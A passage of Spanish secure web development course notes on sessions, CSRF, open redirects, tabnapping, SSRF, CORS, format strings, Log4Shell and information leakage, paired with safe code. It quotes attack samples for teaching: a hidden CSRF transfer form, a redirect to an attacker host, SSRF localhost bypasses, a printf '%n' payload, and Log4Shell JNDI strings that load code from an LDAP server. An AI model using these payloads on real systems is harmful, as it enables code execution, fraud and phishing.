- El protocolo original de la web (**HTTP**) **no tenía forma de implementar sesiones**: cada petición es independiente (*stateless*).
- Las cookies ofrecen un **mecanismo simple** para soportarlas: tras el login, el servidor envía una cookie con un **identificador de sesión**, y el navegador la devuelve en cada petición para que el servidor sepa quién es.

### Implementar sesiones de login de forma segura

Lo habitual en la web: un **formulario de login**. Si el login es correcto, el servidor envía un **identificador de sesión** (*session id*) en una cookie: simplemente un **número aleatorio grande que nadie más puede adivinar**. Desde entonces, el navegador envía esa cookie en cada petición; el servidor **comprueba el session id**, busca el **usuario** asociado y le permite hacer lo que esté **autorizado** a hacer.

Los **frameworks** suelen gestionar las sesiones por ti, pero **verifica que la implementación sea segura**. Lo que hay que comprobar (y, si el framework no lo hace solo, añadir):

**1. Identificadores de sesión impredecibles**

Si el atacante consigue el session id, actúa **con los mismos privilegios** que el usuario. Por eso:

- Al menos **128 bits de datos aleatorios**.
- Generado con un **generador de números pseudoaleatorios criptográficamente seguro (CSPRNG)**. Nada adivinable: ni "el último id + 1" ni las llamadas normales a `random()` (`Math.random()` en JS **no** sirve).
- **Cifrar** el session id entre servidor y navegador: atributo **`Secure`** y comunicación **siempre por HTTPS (TLS)**.

```js
const crypto = require('node:crypto');
const sessionId = crypto.randomBytes(32).toString('base64url');   // 256 bits, CSPRNG ✅
// ❌ Math.random().toString(36)  → predecible
```

**2. Atributos seguros en la cookie**

- **`HttpOnly`** siempre que sea práctico (JavaScript no puede leerla).
- Considera usar **cookies de sesión** (sin expiración) para la información de login.
- Si usas **cookies permanentes**, limita su vida a **pocos días**: se guardan **en disco** y un atacante podría acceder a ellas.

**3. Login y logout que funcionen bien**

- **Cada login correcto debe generar un session id NUEVO**. Nunca reutilizar valores de sesión, aunque el usuario ya tuviera una sesión activa. Si no, la app puede ser vulnerable a **fijación de sesión** (*session fixation*): el atacante le "planta" a la víctima un session id que él conoce; la víctima inicia sesión con él, y el atacante queda dentro con esa misma sesión.
- **El logout debe funcionar de verdad**:
  - **invalidar** el session id **en el servidor** (quitarlo del almacén de sesiones activas);
  - pedir al navegador que **borre** la cookie de sesión o su valor.
- Los usuarios esperan que cerrar sesión **reduzca el riesgo**, pero incluso grandes sitios, a veces, no cerraban de verdad la sesión.

```js
// express-session
app.post('/login', async (req, res, next) => {
  const user = await autenticar(req.body);
  if (!user) return res.status(401).json({ error: 'Usuario o contraseña incorrectos' });
  req.session.regenerate((err) => {           // ✅ id NUEVO en cada login (anti session fixation)
    if (err) return next(err);
    req.session.userId = user.id;
    res.json({ ok: true });
  });
});

app.post('/logout', (req, res, next) => {
  req.session.destroy((err) => {              // ✅ invalida en el servidor
    if (err) return next(err);
    res.clearCookie('connect.sid');           // ✅ borra la cookie en el navegador
    res.json({ ok: true });
  });
});
```

**4. Expiración automática de las sesiones**

Cierra automáticamente las sesiones **inactivas**:

- **Sin expiración** (cookie de sesión): la sesión termina al cerrar el navegador.
- **Con expiración explícita**: los usuarios inactivos se desconectan solos (p. ej. `rolling: true` + `maxAge` en express-session renueva la expiración con cada actividad).

La mayoría de frameworks lo permiten configurar fácilmente.

> Un manejo fiable de las sesiones (**creación, renovación, logout y expiración**) es esencial para proteger las cuentas y evitar ataques basados en sesiones.

> Fijación de sesión: [CWE-384](https://cwe.mitre.org/data/definitions/384.html), #37 del CWE Top 25 de 2019.

## Cross-Site Request Forgery (CSRF)

Otro ataque al que las webs han sido vulnerables a menudo es la **falsificación de peticiones entre sitios** (*cross-site request forgery*, **CSRF** o **XSRF**). Hoy es **menos frecuente**, pero aún puede ocurrir. Es un buen ejemplo de cómo **clases enteras de vulnerabilidades se vuelven menos comunes** cuando los sistemas adoptan **valores por defecto más seguros** (como `SameSite=Lax`).

### Qué es

El atacante **engaña al usuario para que envíe datos a un servidor**, y el servidor interpreta la petición **como si el usuario la hubiera hecho a propósito**.

Ejemplo: el atacante pone en **su propia web** un formulario con un botón, pero hace que el navegador del usuario lo **envíe a otro servidor**. Si el usuario tiene **sesión iniciada** en ese servidor (p. ej. su **banco**), el navegador adjunta su cookie de sesión, el servidor ve una petición con una **sesión válida** y puede hacer algo que el usuario **nunca quiso** (como **transferir dinero al atacante**).

```html
<!-- En https://sitio-malicioso.com -->
<form action="https://banco.com/transferir" method="POST">
  <input type="hidden" name="destino" value="cuenta-del-atacante">
  <input type="hidden" name="monto" value="1000000">
  <button>¡Reclama tu premio!</button>
</form>
<!-- o incluso enviado automáticamente con JavaScript, sin clic -->
```

```mermaid
sequenceDiagram
    participant V as Víctima (sesión abierta en el banco)
    participant M as sitio-malicioso.com
    participant B as banco.com
    V->>M: Visita la web del atacante
    M-->>V: Página con formulario oculto hacia banco.com
    V->>B: POST /transferir (el navegador adjunta la cookie de sesión)
    B-->>V: Transferencia hecha (cree que la pidió el usuario)
```

### Relación con el XSS

En cierto modo, el CSRF es **lo contrario** del XSS:

| | **XSS** | **CSRF** |
| --- | --- | --- |
| Qué confianza explota | La del **usuario en el servidor**: el navegador ejecuta código malicioso que parece venir del sitio | La del **servidor en el cliente**: el servidor cree que el usuario hizo la petición a propósito |
| A quién engaña | Al **cliente** (navegador) | Al **servidor** |

> **El XSS engaña a los clientes; el CSRF engaña a los servidores.**

## Redirecciones abiertas (*open redirect*)

Una aplicación web **no debe aceptar una entrada controlada por el usuario que indique un enlace a otro servidor** y luego, **sin controles estrictos**, usarla para **redirigir**. Si lo hace, tiene una **redirección abierta**.

**Ejemplo** (basado en CWE-601): el servidor tiene una ruta `/redirect` que acepta un parámetro `url=` y simplemente redirige a ese valor. El atacante crea:

```html
<a href="https://bank.example.com/redirect?url=https://attacker.example.net">Haz clic para iniciar sesión</a>
```

- Al ver el enlace, el usuario cree que va a un dominio de confianza (`bank.example.com`), y técnicamente **es así**…
- …pero una vez hace clic, ese dominio de confianza lo **redirige en silencio** a un dominio **no confiable y potencialmente peligroso** (`attacker.example.net`), p. ej. una copia del login del banco.
- Hace el **phishing** mucho más convincente: el usuario cree que está tratando con un sitio de confianza.

> Los usuarios casi nunca vuelven a mirar la barra de direcciones tras hacer clic. El diseño de seguridad **no debe depender** de que usuarios ocupados noten cambios sutiles en a dónde han sido redirigidos.

**Problema relacionado: los *forwards*.** La aplicación envía la petición a **otra parte de la misma aplicación**, y puede tratarla por error como una **petición interna** en vez de reconocer que viene de un usuario externo, dándole **privilegios que no le corresponden**.

### Recomendaciones de OWASP

Del *OWASP Unvalidated Redirects and Forwards Cheat Sheet*:

1. **Evitar** usar redirecciones y *forwards*.
2. Si se usan, **no permitir la URL como entrada del usuario** para el destino.
3. Donde sea posible, que el usuario dé un **nombre corto, ID o token** que el servidor **traduce** a la URL completa de destino.
   - Es la **mayor protección** contra la manipulación de la URL.
   - Cuidado con no crear una vulnerabilidad de **enumeración** (que recorriendo IDs se descubran todos los destinos posibles).
4. Si no se puede evitar la entrada del usuario, asegurar que el valor es **válido**, **apropiado** para la aplicación y **autorizado** para ese usuario.
5. **Sanear** la entrada con una **lista de URLs de confianza** (lista de hosts o una regex), con enfoque de **lista blanca**, nunca lista negra.

```js
// ❌ Redirección abierta
app.get('/redirect', (req, res) => res.redirect(req.query.url));

// ✅ Opción 1: mapear un id a destinos propios (lo más seguro)
const DESTINOS = { perfil: '/perfil', ayuda: '/ayuda', docs: 'https://docs.mi-empresa.com' };
app.get('/redirect', (req, res) => {
  const destino = DESTINOS[req.query.to];
  if (!destino) return res.status(400).end();
  res.redirect(destino);
});

// ✅ Opción 2: solo rutas relativas del propio sitio (p. ej. ?next= tras el login)
function esRutaLocal(next) {
  return typeof next === 'string' && next.startsWith('/') && !next.startsWith('//') && !next.includes('\\');
}
res.redirect(esRutaLocal(req.query.next) ? req.query.next : '/');

// ✅ Opción 3: lista blanca de hosts
const HOSTS = new Set(['docs.mi-empresa.com', 'blog.mi-empresa.com']);
const u = new URL(req.query.url);                    // lanza si no es una URL válida
if (u.protocol !== 'https:' || !HOSTS.has(u.hostname)) return res.status(400).end();
res.redirect(u.href);
```

> Ojo: `//attacker.example.net` (URL relativa al protocolo) y `/\attacker.example.net` también llevan a otro dominio: por eso la comprobación de "ruta local" descarta `//` y `\`.

> Redirección abierta: [CWE-601](https://cwe.mitre.org/data/definitions/601.html), #37 del CWE Top 25 en 2021 (#32 en 2019).

## `target` con nombre, `window.open` y *tabnapping*

Un problema curioso que muchos desarrolladores web desconocen.

- `<a href=...>` crea un enlace; `<a href=... target=...>` hace que, al hacer clic, se abra en un **"destino" con nombre**. `target="_blank"` lo abre en una **pestaña nueva**.
- Históricamente `_blank` podía ser una vulnerabilidad, pero **la especificación HTML se cambió** y los navegadores modernos ya lo corrigieron.

### El caso que todavía hay que vigilar

Hay problema si se cumplen **las tres cosas a la vez**:

1. Usas `<a>` con un **`target` con nombre**, o `window.open()` con un destino con nombre, **y**
2. la página nueva es de **otro sistema en el que no confías del todo**, **y**
3. el nombre del destino **no es** uno de los valores seguros: `_self` (por defecto en `<a>`), `_blank` (por defecto en `window.open()`), `_parent` o `_top`.

**Qué hacer:**
- Al cargar páginas de otros sitios, **no uses destinos con nombre** (salvo los seguros).
- Si de verdad lo necesitas, añade **`rel="noopener"`** a la etiqueta `<a>` (en `window.open`, la opción `'noopener'`).

```html
<!-- ❌ Destino con nombre hacia un sitio externo -->
<a href="https://externo.example" target="ventanaAyuda">Ayuda</a>

<!-- ✅ -->
<a href="https://externo.example" target="ventanaAyuda" rel="noopener">Ayuda</a>
<a href="https://externo.example" target="_blank">Ayuda</a>   <!-- noopener implícito en navegadores modernos -->
```

```js
window.open('https://externo.example', 'ventanaAyuda', 'noopener');   // ✅
```

### Por qué es un problema

Los navegadores mantienen compatibilidad con sistemas antiguos: con un destino con nombre, **reutilizan** una ventana existente con ese nombre (o la crean), y le dan un valor **`opener`** que apunta a la página que la abrió. Era habitual en webs antiguas con *pop-ups*, y funciona bien si la ventana con nombre es de confianza.

Pero si la nueva página es de un sitio **no confiable**, puede **manipular la página que la abrió**: es el ***tabnapping*** (el nuevo sitio toma el control de otra pestaña). Sin contramedida, la página receptora podría:

- **forzar a la página original a navegar a otra** (`window.opener.location.href = nuevaURL`);
- mostrar una página **que parece la original** pero está en otro sitio (p. ej. un login falso);
- **engañar al usuario** para que haga acciones en una página que parece la misma, pero no lo es.

```mermaid
sequenceDiagram
    participant U as Usuario
    participant A as Pestaña A: tu sitio
    participant B as Pestaña B: sitio externo
    U->>A: Clic en enlace (target con nombre, sin noopener)
    A->>B: Abre el sitio externo (B.opener = A)
    B->>A: window.opener.location = "https://falso-tu-sitio.com/login"
    U->>A: Vuelve a la pestaña A: ve "tu sitio" pidiendo login otra vez
```

### Protecciones de los navegadores modernos

- Antes era mucho más común porque **también afectaba a `_blank`**. Hoy los navegadores **añaden `rel="noopener"` automáticamente** con `_blank`.
- Los otros destinos "seguros" también están protegidos porque operan **dentro del mismo origen**.
- **En los casos poco comunes** (destinos con nombre propios), **la protección la tienes que añadir tú**.

### ¿Y `rel="noreferrer"`?

Puede que veas guías antiguas que recomiendan `rel="noreferrer"`:

- **Ya no hace falta** mientras mantengas la **política de referrer por defecto**: los navegadores modernos usan **`strict-origin-when-cross-origin`**, así que el otro sitio ve **el dominio**, pero **no la ruta ni la URL detallada**.
- Si **relajas** la política de referrer (hazlo con cuidado), `rel="noreferrer"` evita que la información detallada llegue al otro sitio **en ese enlace concreto**. Se pueden combinar: `rel="noopener noreferrer"`.
- En general, **mejor usar valores por defecto seguros** que intentar poner un valor seguro en cada uso.

Referencia histórica: *Security Vulnerability and Browser Performance Impact of Target="_blank"*, Darren Sim (2019).

## URLs no confiables y SSRF

Una **URL** (*Uniform Resource Locator*) identifica un recurso web **por su ubicación**. Técnicamente es un tipo de **URI** (*Uniform Resource Identifier*), pero aquí se usan como sinónimos.

Según la **RFC 3986**:

```text
URI:        scheme:[//authority]path[?query][#fragment]
authority:  [userinfo@]host[:port]
```

```text
https://usuario:clave@api.ejemplo.com:8443/v1/datos?id=7#parte
└─┬─┘   └─────┬─────┘ └──────┬──────┘ └┬─┘└───┬───┘ └┬─┘ └─┬─┘
scheme     userinfo        host       port   path   query fragment
```

A veces los usuarios no confiables te dan datos que quieres **usar como URL** (o convertir en una) para pedir más información. Es peligroso: **las URLs son muy potentes** y el atacante puede intentar explotar cualquiera de sus capacidades:

| Parte | Qué puede hacer el atacante |
| --- | --- |
| **scheme** | No tiene por qué ser `https:`: puede ser `file:` (leer un archivo local) o algo raro como `gopher:`. Truco: pedir un esquema (como `gopher:`) a un servicio que habla **otro protocolo**; la confusión puede permitir un ataque (p. ej. mandar comandos a Redis o SMTP) |
| **host** | Puede no ser el esperado: **cualquier otro equipo**, o **el propio servidor** que hace la petición (`localhost`, `127.0.0.1`, `169.254.169.254`: los metadatos de la nube) |
| **userinfo / port** | Puede incluir un usuario y/o un **puerto**: con el puerto puede pedir una conexión a **cualquier puerto** de un equipo (escaneo de la red interna) |
| **codificación** | Una URL puede **codificar caracteres** de muchas formas para cualquiera de estos datos (`%2e`, IPs en decimal o hexadecimal…) |

```js
new URL('https://2130706433/').hostname;   // '127.0.0.1' (IP escrita en decimal)
new URL('https://0x7f.1/').hostname;       // '127.0.0.1' (otra forma de escribirla)
// Por eso hay que comparar el hostname YA NORMALIZADO, nunca el texto original
```

Si se engaña a un **servidor** para que pida una URL mal comprobada, se llama **falsificación de peticiones del lado del servidor** (***server-side request forgery*, SSRF**). Es el **A10 de OWASP 2021** que vimos en el curso de OWASP.

> Los SSRF suelen funcionar porque los servidores **confían en las URLs más de lo que deberían**. Trata toda URL no confiable como **potencialmente peligrosa**, aunque parezca inofensiva.

### Solución

- **Limita al máximo cómo construyes** cualquier URL que pidas.
- Si es posible, **no uses datos no confiables** para crearlas.
- Si no hay más remedio (pasa a menudo), **limita al máximo** las URLs que se pueden construir y asegúrate de que **solo se puedan construir URLs seguras**. Hoy, en muchos casos:
  - un **único esquema** (`https:`);
  - **sin** puertos ni usuarios;
  - **lista blanca de hosts**.

```js
const HOSTS = new Set(['api.proveedor.com', 'cdn.proveedor.com']);

function urlSegura(texto) {
  let u;
  try { u = new URL(texto); } catch { return null; }
  if (u.protocol !== 'https:') return null;            // solo https
  if (u.username || u.password || u.port) return null; // sin userinfo ni puerto
  if (!HOSTS.has(u.hostname)) return null;             // lista blanca de hosts
  return u;
}

const u = urlSegura(req.body.webhook);
if (!u) return res.status(400).json({ error: 'URL no permitida' });
await fetch(u, { redirect: 'error' });   // y no seguir redirecciones hacia otros hosts
```

> Mejor aún: que el usuario elija un **id** y el servidor lo traduzca a una URL propia (como con las redirecciones abiertas). Defensa en profundidad: bloquear en la red (egress) el acceso del servidor a direcciones internas y a `169.254.169.254`.

> SSRF: [CWE-918](https://cwe.mitre.org/data/definitions/918.html); **#10 del OWASP Top 10 de 2021**, #24 del CWE Top 25 de 2021 (#30 en 2019).

## Política del mismo origen y CORS

Cuando el navegador recibe un HTML, ese HTML puede **referirse libremente** a imágenes, vídeos, hojas de estilo CSS y scripts, y el navegador intentará obtenerlos y usarlos **vengan del sitio que vengan**.

Pero cuando el navegador **ejecuta un script** (JavaScript), sería peligroso dejar que ese script **interactúe libremente con cualquier sitio**: un script malicioso podría **enviar datos privados** a otro sitio a escondidas, o **atacar** otros sitios (explotar vulnerabilidades, lanzar un DDoS…).

### Política del mismo origen (*same-origin policy*)

Para evitarlo, los navegadores aplican a los programas JavaScript del cliente la **política del mismo origen**: solo pueden **interactuar con el mismo origen** (incluido **leer** sus recursos). Así los scripts no confiables quedan **aislados** y no pueden leer ni enviar datos entre sitios.

El **origen** de una URL es la combinación de **protocolo + puerto + host**:

| URL | Origen | ¿Mismo origen que `https://example.com/foo`? |
| --- | --- | --- |
| `https://example.com/bar` | (https, 443, example.com) | ✅ Sí: solo cambia la ruta |
| `http://example.com/foo` | (http, 80, example.com) | ❌ Distinto protocolo |
| `https://example.com:8443/foo` | (https, 8443, example.com) | ❌ Distinto puerto |
| `https://api.example.com/foo` | (https, 443, api.example.com) | ❌ Distinto host (los subdominios cuentan) |

El objetivo es **aislar los documentos potencialmente maliciosos** (Mozilla, *Same-origin policy*).

### CORS: relajar la política de forma controlada

La política del mismo origen evita muchos problemas, pero a veces es **demasiado estricta** (p. ej. tu frontend en `app.mi-empresa.com` llama a tu API en `api.mi-empresa.com`). Un sitio puede **permitir expresamente** que JavaScript de **otros orígenes** interactúe con él usando **CORS** (*Cross-Origin Resource Sharing*):

- **Útil**, porque relaja las restricciones de la política del mismo origen.
- **Peligroso** si se usa mal: puede **abrir vulnerabilidades**.
- Especificado en detalle en la especificación **WHATWG Fetch**; Mozilla tiene un buen resumen.

**Cómo funciona, en resumen:**

- El **servidor declara** qué **otros orígenes** pueden acceder a qué **recursos (URLs)** y con qué **verbos HTTP** (`GET`, `POST`, `DELETE`…).
- El **navegador pide** esa información y la usa para decidir si el JavaScript del cliente puede hacer la petición entre orígenes.
- Se intercambia mediante **cabeceras HTTP** adicionales (`Origin`, `Access-Control-Allow-Origin`, `Access-Control-Allow-Methods`…).
- Se usa en las peticiones entre orígenes de **`XMLHttpRequest`** y **`fetch`**, entre otros casos.

```http
GET /api/datos HTTP/1.1
Origin: https://app.mi-empresa.com

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://app.mi-empresa.com
```

> CORS es potente, pero conceder un acceso **amplio o demasiado permisivo** puede exponer sin querer **datos o funciones sensibles**.

### Tipos de peticiones CORS: simples y con *preflight*

Hay dos tipos de peticiones CORS. Es una **optimización**: las **simples** usan una sola interacción y las **con *preflight*** (verificación previa), dos. Toda petición CORS que no pueda hacerse como simple, el navegador la convierte **automáticamente** en *preflight*. Como tiene más latencia, cuando puedas escribe el código del cliente para usar peticiones simples.

**Petición simple** (se cumplen todas):
- Método **`GET`, `HEAD` o `POST`**.
- Solo cabeceras que pone el navegador automáticamente, más algunas **"seguras" para CORS** (*CORS-safelisted*): `Accept`, `Accept-Language`, `Content-Language`, `Viewport-Width`, `Width`.
- `Content-Type` es uno de: `application/x-www-form-urlencoded`, `multipart/form-data` o `text/plain`.
- Algunos requisitos más (ver la especificación).

El navegador envía la petición normal **añadiendo la cabecera `Origin`**. El servidor decide y responde con **`Access-Control-Allow-Origin`** (`*` = cualquier origen). El navegador compara ese valor con el origen de la petición y **solo deja al script leer la respuesta si coinciden**.

**Petición con *preflight*:** antes de la petición real, el navegador envía una petición **`OPTIONS`** con el `Origin` y otros detalles para saber si es **"seguro enviarla"**. Si el servidor la aprueba, se envía la petición real. (Ojo: algunos navegadores **no siguen redirecciones** en el *preflight*; ver la documentación de Mozilla.)

```mermaid
sequenceDiagram
    participant JS as JS en app.mi-empresa.com
    participant API as api.mi-empresa.com
    JS->>API: OPTIONS /pedidos (Origin, Access-Control-Request-Method: DELETE)
    API-->>JS: Access-Control-Allow-Origin: https://app.mi-empresa.com, Allow-Methods: DELETE
    JS->>API: DELETE /pedidos/7 (Origin: https://app.mi-empresa.com)
    API-->>JS: 204 + Access-Control-Allow-Origin
```

> Un `POST` con `Content-Type: application/json`, o cualquier petición con `Authorization`, **siempre** lleva *preflight*.

### Credenciales y CORS

- **Por defecto** el navegador **no envía credenciales** (cookies ni autenticación HTTP) en una petición CORS. Hay que activarlo expresamente (`credentials: 'include'` en `fetch`, `withCredentials` en `XMLHttpRequest`).
- Si se envían, el servidor debe responder **`Access-Control-Allow-Credentials: true`**; si no, el JavaScript no recibe el resultado.
- **Mucho cuidado** con esto: si se usa, sé **muy estricto** con los orígenes permitidos. Es **mucho más seguro evitar** `Access-Control-Allow-Credentials`, porque permite **control programático con credenciales desde otro origen** (p. ej. leer datos privados del usuario logueado desde otro sitio).

```js
// ❌ Reflejar cualquier Origin + credenciales: cualquier web lee los datos del usuario logueado
app.use(cors({ origin: true, credentials: true }));

// ✅ Lista blanca exacta de orígenes
app.use(cors({
  origin: ['https://app.mi-empresa.com'],
  methods: ['GET', 'POST'],
  credentials: true,          // solo si de verdad hace falta
}));
```

> El navegador **no permite** `Access-Control-Allow-Origin: *` junto con credenciales; por eso el error típico es "reflejar" el `Origin` recibido, que equivale a permitir cualquier origen.

### Respuestas públicas y respuestas que dependen del origen

- Si cierta información es **pública** y **nunca varía** (no depende de quién ni desde dónde se pida), considera responder `Access-Control-Allow-Origin: *` a los `GET`: así el JavaScript de cualquier sitio puede obtenerla y usarla. Facilita un poco las peticiones automatizadas (DDoS), pero muchos sitios quieren que cierto contenido sea ampliamente accesible y manejan el DDoS por otras vías.
- Si la respuesta **varía según el origen** (pasa siempre que `Access-Control-Allow-Origin` tiene un valor concreto y no `*`), incluye **siempre** la cabecera **`Vary: Origin`**. Le dice al navegador (y a las cachés) que la respuesta depende del origen, y evita que la información de un origen **se filtre a otro** a través de CORS. (El paquete `cors` de Express la añade automáticamente.)

Más información: [enable-cors.org](https://enable-cors.org/), la especificación *Fetch* de WHATWG y la documentación de Mozilla sobre *Same-origin policy* y *CORS*.

## Cadenas de formato y plantillas

Producir resultados puede ser complicado. Casi todos los lenguajes ofrecen mecanismos para facilitar la salida (¡ya el **FORTRAN original de 1956** los tenía!): **cadenas de formato** (*format strings*) y **sistemas de plantillas**. Son potentes, aceleran el desarrollo e incluso **ayudan a defenderse** (muchos sistemas de plantillas evitan el XSS escapando por defecto).

**Pero cuidado con dejar que usuarios no confiables controlen el formato de salida** (cadenas de formato o plantillas de fuentes no confiables):

- Algunos sistemas de formato pueden **ejecutar código arbitrario** o **revelar información** más allá de los valores aprobados.
- Aunque no puedan ejecutar código, por definición **controlan la salida**: pueden crear resultados **engañosos** o que **saturen** el destino de la salida.

### Por qué las cadenas de formato de C son especialmente peligrosas

Algunos lenguajes, sobre todo **C**, **asumen que la cadena de formato es siempre confiable**. Si el atacante controla la cadena de formato de la familia **`printf()`** (`fprintf`, `snprintf`…), puede:

| Con… | Consecuencia |
| --- | --- |
| Especificadores de ancho (`%999999d`) | Hacer la salida **arbitrariamente larga** → **desbordamientos de búfer** |
| `%x`, `%s`, `%p` sin argumentos | **Imprimir zonas de memoria arbitrarias** → filtrar información confidencial |
| **`%n`** | **Escribir en memoria** → alterar el comportamiento del programa |

```c
printf(entrada_usuario);        // ❌ la entrada ES la cadena de formato: "%x %x %x %n"
printf("%s", entrada_usuario);  // ✅ cadena de formato constante; la entrada es solo un dato
```

El mismo riesgo aplica a `syslog()`, `setproctitle()` y muchas funciones cuyo nombre **contiene `log`**, **empieza por `err` o `warn`** o **termina en `printf`**.

### Prácticas más seguras en otros lenguajes

Los sistemas de formato de casi todos los demás lenguajes son **menos peligrosos**, pero aún puede haber problemas:

- **No dejes** que usuarios no confiables proporcionen la cadena de formato.
- Si tienes que aceptar **plantillas no confiables**, **valídalas a fondo** y **restringe** lo que pueden contener.
- Usa **librerías de plantillas diseñadas** para manejar plantillas no confiables de forma segura (*sandboxed*).

Incluso con librerías seguras, quien controla la plantilla puede generar **muchísima salida**. Asegúrate de que no dañe el sistema, p. ej. mostrando la salida **solo al usuario que creó la plantilla**: así el atacante solo se ataca **a sí mismo**.

```js
// ❌ El usuario controla la PLANTILLA (SSTI): en EJS puede ejecutar código en el servidor
ejs.render(req.body.plantilla, datos);
// ✅ La plantilla es tuya; el usuario solo aporta DATOS
res.render('factura', { cliente: req.body.nombre });
```

### Internacionalización (i18n) y localización (l10n)

Muchos sistemas de formato soportan **i18n/l10n**. Por ejemplo, **`gettext()`** elige un texto o plantilla según el **locale** del usuario, que normalmente proporciona un usuario **no confiable**. **No pasa nada**, siempre que su **único efecto** sea **elegir entre cadenas de formato o plantillas en las que tú confías** (y valida el locale contra la lista de idiomas disponibles).

### Caso real: Log4Shell / log4j ([CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228))

**log4j** es un componente **Java** de logging usadísimo (en iPhones de Apple, Teslas, el chat de Minecraft…). **Log4Shell** es una vulnerabilidad **extremadamente grave** en la serie **log4j 2.x**:

- Según el NVD: un atacante que pueda **controlar los mensajes de log o sus parámetros** puede **ejecutar código arbitrario cargado desde servidores LDAP** cuando la **sustitución de búsquedas en mensajes** está activada.
- **Fácil de disparar**: basta con que se registre un texto como `${jndi:ldap://45.83.193.150:1389/Exploit}` (en un *User-Agent*, un nombre de usuario, un mensaje de chat…).
- El proyecto tenía **casi 8.000 pruebas** y **ninguna lo detectó**: comprobaban que lo deseado **funcionaba**, pero no que lo **no deseado** **no funcionara** (faltaban **pruebas negativas**).

```mermaid
flowchart LR
    A["Atacante envía<br/>User-Agent: ${jndi:ldap://evil:1389/x}"] --> B["La app registra el User-Agent con log4j"]
    B --> C["log4j interpreta ${jndi:...}<br/>como búsqueda"]
    C --> D["Consulta el LDAP del atacante"]
    D --> E["Descarga y ejecuta<br/>código Java del atacante (RCE)"]
```

> Es un ejemplo de **dejar que usuarios no confiables controlen el formato de salida**, en este caso permitiendo **ejecutar código arbitrario**. Desconfía de dar ese nivel de control.

## Minimizar la información que se revela (*feedback*)

**No des información relevante para la seguridad ni sensible a usuarios no confiables.** Si falla una petición privilegiada, **informa del fallo sin decir por qué**. En resumen: minimiza el *feedback* que pueda comprometer la seguridad y envía el **diagnóstico detallado a los logs de auditoría**.

| Situación | Qué hacer | Por qué |
| --- | --- | --- |
| **Antes de autenticar** (servicio de red, programa de login) | Da la **mínima información**; en especial, **no reveles el número de versión** | Si se descubre una vulnerabilidad en esa versión, quienes no actualicen **anuncian que son vulnerables** |
| **Escribir una contraseña** | No muestres la contraseña completa mientras se escribe; **como mucho, el último carácter**. En HTML, `type="password"`. Un icono de **"ojo"** para mostrarla está bien, porque solo se muestra **a petición explícita** del usuario, no por defecto | Mostrarla entera la expone a otros |
| **Login fallido** | Mensaje genérico: **"usuario o contraseña incorrectos"**. No digas si falló el usuario o la contraseña | Si no, el atacante **confirma usuarios válidos** y le facilitas los siguientes ataques |
| **Registro con un email** | **No reveles si el email ya existe** | El atacante podría saber qué emails tienen cuenta (**enumeración de cuentas**) |
| **Recuperar contraseña** | **No indiques si la cuenta existe** | Mismo motivo |
| **En general** | No muestres datos sensibles o privados **salvo que hagan falta en ese momento** | Menos exposición |

```js
// Recuperar contraseña: misma respuesta exista o no la cuenta
app.post('/password-reset', async (req, res) => {
  const user = await User.findOne({ email: String(req.body.email) });
  if (user) await enviarCorreoReset(user.email);       // email confirmado de la BD
  logger.info({ event: 'password_reset_requested', found: Boolean(user) });
  res.json({ message: 'Si el correo está registrado, recibirás un enlace.' });
});
```

> Ojo también con las diferencias de **tiempo de respuesta** (enviar un correo tarda más): si son grandes, también revelan si la cuenta existe. Se puede encolar el envío (p. ej. con BullMQ) para responder igual de rápido.

### Logs de auditoría desde el principio

- **Implementa los logs de auditoría pronto** en el desarrollo.
- Si necesitas información detallada para depurar, **regístrala en los logs** en vez de mostrarla al usuario.
- Unos buenos logs permiten capturar información útil del estado **sin exponerla** a usuarios no confiables, y tenerlos desde el principio **reduce la tentación** de filtrar detalles en los mensajes que ve el usuario.

### Impedir el acceso a información no autorizada

Asegúrate de que los usuarios **no puedan acceder a información no autorizada**: define claramente los **permisos** y los **espacios de nombres** (p. ej. filtrar siempre por el dueño: `Pedido.find({ _id, userId: req.user.id })`, nunca solo por `_id`).

> Exposición de información sensible a un actor no autorizado: [CWE-200](https://cwe.mitre.org/data/definitions/200.html), **#4 del CWE Top 25 en 2019** (#20 en 2021).

## Cachés y datos sensibles

Las **cachés** (copias intermedias de los datos) **mejoran mucho el rendimiento**. Pero si sirves información **muy sensible**, **evita cachearla** siempre que sea práctico:

- Sirve los datos sensibles **solo desde páginas controladas**.
- **Desactiva la caché por completo** en el **servidor**, el **cliente** y **cualquier proxy** intermedio.
- Reduce el riesgo de **exposición accidental** y aplica el principio de **mínimo privilegio**.

La caché puede ocurrir en cualquier parte del sistema, pero el cacheo innecesario de datos sensibles es especialmente común **en la salida**.

### Desactivar la caché con cabeceras HTTP

En el servidor, las cachés más usadas son **memcached** y **Redis**. Para desactivar la caché del **navegador** y de los **proxies web**:

```http
Cache-Control: no-cache, no-store, must-revalidate
Pragma: no-cache
Expires: 0
```

Algunas de estas cabeceras solo importan para navegadores **muy antiguos**. Si solo te importan los navegadores actuales, basta con:

```http
Cache-Control: no-store, must-revalidate
```

```js
// Express: rutas con datos sensibles
app.use('/api/cuenta', (req, res, next) => {
  res.set('Cache-Control', 'no-store, must-revalidate');
  next();
});
```

> `no-store` = no guardar **nada** (ni en disco ni en memoria). `no-cache` **sí** permite guardar, pero obliga a revalidar antes de usarlo: **no basta** para datos sensibles.

### Por qué importa usar los controles correctos

El riesgo **no es teórico**. Muchas webs ignoraron durante años los estándares:

- **HTTP/1.1 (1999)** introdujo **`no-store`** para impedir que el contenido se escribiera en disco, pero muchos sitios se apoyaban **solo** en el comportamiento específico de **Internet Explorer**.
- Una evaluación de **2017** (Independent Security Evaluators, *Industry-wide Misunderstandings of HTTPS*) encontró que el **70 %** de los sitios financieros, sanitarios, de seguros y de servicios públicos probados **no impedían que el navegador cacheara contenido sensible**, porque solo usaban la petición **no estándar**.

**Lecciones:**
- Usa siempre una **interfaz estándar** para pedir una capacidad de seguridad: es más probable que siga funcionando en el futuro.
- Considera **comprobaciones adicionales** para asegurar que los datos cacheados solo se envían a **quien está autorizado** a recibirlos.

### Caso real: las cachés de ChatGPT (2023)

En 2023 dos problemas relacionados con cachés afectaron a ChatGPT:

| Problema | Qué pasó | Consecuencia |
| --- | --- | --- |
| **Bug en la librería cliente de Redis** | Las peticiones **canceladas** podían **corromper la conexión** y devolver datos de **otro usuario** sin relación | Usuarios **normales** (sin atacar nada) vieron títulos de chats y datos personales de otros: nombre y apellidos, email, dirección de pago, **últimos 4 dígitos de la tarjeta** y su fecha de caducidad |
